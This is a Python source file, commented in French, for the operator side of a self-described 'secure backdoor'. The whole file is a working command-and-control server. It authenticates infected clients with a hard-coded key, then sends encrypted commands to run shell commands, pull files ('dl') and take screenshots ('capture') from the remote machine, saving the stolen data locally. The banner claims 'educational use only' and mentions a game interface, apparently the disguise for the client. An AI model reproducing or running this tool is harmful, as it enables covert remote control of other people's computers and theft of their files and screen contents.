# SERVEUR BACKDOOR SÉCURISÉ
# Chiffrement AES-256 + Authentification

import socket
import sys
import time
import os
import hashlib
import base64
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

# Configuration sécurisée
HOST_IP = ""
HOST_PORT = 32000
MAX_DATA_SIZE = 65536
SECRET_KEY = "SuperSecretEducationalKey2024!"  # Même clé que le client

# Variables globales
cipher = None

def generate_cipher():
    """Génère le cipher AES à partir de la clé secrète"""
    global cipher
    password = SECRET_KEY.encode()
    salt = b'educational_salt_2024'  # Même salt que le client
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=100000,
    )
    key = base64.urlsafe_b64encode(kdf.derive(password))
    cipher = Fernet(key)

def encrypt_data(data):
    """Chiffre les données"""
    if isinstance(data, str):
        data = data.encode()
    return cipher.encrypt(data)

def decrypt_data(encrypted_data):
    """Déchiffre les données"""
    return cipher.decrypt(encrypted_data)

def format_bytes(bytes_size):
    """Formate la taille en bytes de manière lisible"""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if bytes_size < 1024.0:
            return f"{bytes_size:.1f} {unit}"
        bytes_size /= 1024.0
    return f"{bytes_size:.1f} TB"

def print_progress_bar(current, total, filename="", width=50):
    """Affiche une barre de progression pour le téléchargement"""
    if total == 0:
        return
    
    percent = (current / total) * 100
    filled_width = int(width * current // total)
    bar = '█' * filled_width + '░' * (width - filled_width)
    
    current_str = format_bytes(current)
    total_str = format_bytes(total)
    
    print(f"\r📥 {filename}: [{bar}] {percent:.1f}% ({current_str}/{total_str})", end='', flush=True)

def authenticate_client(connexion_socket):
    """Authentifie le client"""
    try:
        # Recevoir la taille du token
        header_data = connexion_socket.recv(13)
        if not header_data:
            return False
        
        token_size = int(header_data.decode())
        
        # Recevoir le token chiffré
        encrypted_token = connexion_socket.recv(token_size)
        if not encrypted_token:
            return False
        
        # Déchiffrer et vérifier le token
        try:
            decrypted_token = decrypt_data(encrypted_token).decode()
            expected_token = hashlib.sha256(SECRET_KEY.encode()).hexdigest()
            
            if decrypted_token == expected_token:
                connexion_socket.sendall(b"AUTH_OK")
                return True
            else:
                connexion_socket.sendall(b"AUTH_FAIL")
                return False
        except Exception:
            connexion_socket.sendall(b"AUTH_ERROR")
            return False
            
    except Exception:
        return False

def socket_receive_all_data(socket_p, data_len, filename=""):
    """Réception de données chiffrées avec barre de progression"""
    current_data_len = 0
    total_data = None
    show_progress = data_len > 1024 * 1024  # Afficher progression si > 1MB
    
    if show_progress:
        print(f"\n🚀 Début du téléchargement sécurisé de {filename} ({format_bytes(data_len)})")
    
    while current_data_len < data_len:
        chunk_len = data_len - current_data_len
        if chunk_len > MAX_DATA_SIZE:
            chunk_len = MAX_DATA_SIZE
        
        data = socket_p.recv(chunk_len)
        if not data:
            if show_progress:
                print(f"\n❌ Erreur: Connexion interrompue")
            return None
        
        if not total_data:
            total_data = data
        else:
            total_data += data
        
        current_data_len += len(data)
        
        # Afficher progression pour gros fichiers
        if show_progress:
            print_progress_bar(current_data_len, data_len, filename)
    
    if show_progress:
        print(f"\n✅ Téléchargement sécurisé terminé: {filename}")
    
    return total_data

def socket_send_command_and_receive_data(socket_p, command, filename=""):
    """Envoie commande chiffrée et reçoit données chiffrées"""
    if not command:
        return None

    try:
        # Chiffrer et envoyer la commande
        encrypted_command = encrypt_data(command)
        command_size = len(encrypted_command)
        header = str(command_size).zfill(13).encode()
        
        socket_p.sendall(header)
        socket_p.sendall(encrypted_command)
        
        # Recevoir la réponse chiffrée
        header_data = socket_receive_all_data(socket_p, 13)
        if not header_data:
            return None
        
        data_len = int(header_data.decode())
        encrypted_data = socket_receive_all_data(socket_p, data_len, filename)
        
        if not encrypted_data:
            return None
        
        # Déchiffrer la réponse
        decrypted_data = decrypt_data(encrypted_data)
        return decrypted_data
        
    except Exception as e:
        print(f"❌ Erreur de communication: {e}")
        return None

def print_banner():
    """Affiche la bannière du serveur sécurisé"""
    banner = """
╔══════════════════════════════════════════════════════════════╗
║                    🔐 SERVEUR BACKDOOR SÉCURISÉ 🔐           ║
║                                                              ║
║  🛡️  Chiffrement AES-256                                    ║
║  🔑 Authentification par token                               ║
║  📡 Communications sécurisées                                ║
║  🎮 Interface de jeu éducatif                                ║
║                                                              ║
║  ⚠️  USAGE ÉDUCATIF UNIQUEMENT ⚠️                           ║
╚══════════════════════════════════════════════════════════════╝
    """
    print(banner)

def main():
    """Fonction principale du serveur sécurisé"""
    print_banner()
    
    # Générer le cipher de chiffrement
    print("🔑 Génération des clés de chiffrement...")
    generate_cipher()
    print("✅ Chiffrement AES-256 initialisé")
    
    # Créer et configurer le socket
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST_IP, HOST_PORT))
    s.listen()
    
    print(f"🚀 Serveur sécurisé en attente sur port {HOST_PORT}...")
    print("🔒 Authentification requise pour les connexions")
    
    try:
        while True:
            connexion_socket, client_adresse = s.accept()
            print(f"\n📡 Tentative de connexion de {client_adresse[0]}:{client_adresse[1]}")
            
            # Authentification du client
            print("🔐 Vérification de l'authentification...")
            if not authenticate_client(connexion_socket):
                print("❌ Authentification échouée - Connexion refusée")
                connexion_socket.close()
                continue
            
            print("✅ Client authentifié avec succès!")
            print(f"🎯 Connexion sécurisée établie avec {client_adresse[0]}:{client_adresse[1]}")
            
            dl_filename = None
            
            try:
                while True:
                    # Demander les infos système
                    infos_data = socket_send_command_and_receive_data(connexion_socket, "infos")
                    if not infos_data:
                        break
                    
                    # Afficher prompt avec informations système
                    prompt = f"🔒 {client_adresse[0]}:{client_adresse[1]} {infos_data.decode()} > "
                    commande = input(prompt)
                    
                    if commande.lower() in ['exit', 'quit']:
                        print("👋 Fermeture de la connexion...")
                        break
                    
                    # Traitement des commandes spéciales
                    commande_split = commande.split(" ")
                    if len(commande_split) == 2 and commande_split[0] == "dl":
                        dl_filename = commande_split[1]
                        print(f"📁 Préparation du téléchargement sécurisé: {dl_filename}")
                    elif len(commande_split) == 2 and commande_split[0] == "capture":
                        dl_filename = commande_split[1] + ".png"
                        print(f"📸 Préparation de la capture d'écran sécurisée: {dl_filename}")
                    
                    # Envoyer commande et recevoir données
                    data_recues = socket_send_command_and_receive_data(connexion_socket, commande, dl_filename or "")
                    
                    if not data_recues:
                        print("❌ Aucune donnée reçue")
                        break
                    
                    # Traitement des réponses
                    if dl_filename:
                        if len(data_recues) == 1 and data_recues == b" ":
                            print(f"❌ Erreur: Le fichier '{dl_filename}' n'existe pas")
                        else:
                            try:
                                with open(dl_filename, "wb") as f:
                                    f.write(data_recues)
                                
                                file_size = len(data_recues)
                                print(f"✅ Fichier '{dl_filename}' téléchargé avec succès ({format_bytes(file_size)})")
                                
                                # Vérifier l'intégrité du fichier
                                if os.path.exists(dl_filename):
                                    actual_size = os.path.getsize(dl_filename)
                                    if actual_size == file_size:
                                        print(f"🔍 Intégrité vérifiée: {format_bytes(actual_size)}")
                                    else:
                                        print(f"⚠️  Attention: Taille différente sur disque: {format_bytes(actual_size)}")
                                        
                            except Exception as e:
                                print(f"❌ Erreur lors de l'écriture: {e}")
                        
                        dl_filename = None
                    else:
                        # Afficher réponse textuelle
                        try:
                            response_text = data_recues.decode('utf-8')
                            print(response_text)
                        except UnicodeDecodeError:
                            print(f"📄 Réponse binaire reçue ({format_bytes(len(data_recues))} bytes)")
            
            except KeyboardInterrupt:
                print("\n⚠️  Interruption détectée")
                break
            except Exception as e:
                print(f"❌ Erreur de communication: {e}")
            finally:
                print(f"🔌 Connexion fermée avec {client_adresse[0]}:{client_adresse[1]}")
                connexion_socket.close()
    
    except KeyboardInterrupt:
        print("\n👋 Arrêt du serveur...")
    finally:
        s.close()
        print("🔒 Serveur sécurisé fermé")

if __name__ == "__main__":
    main()
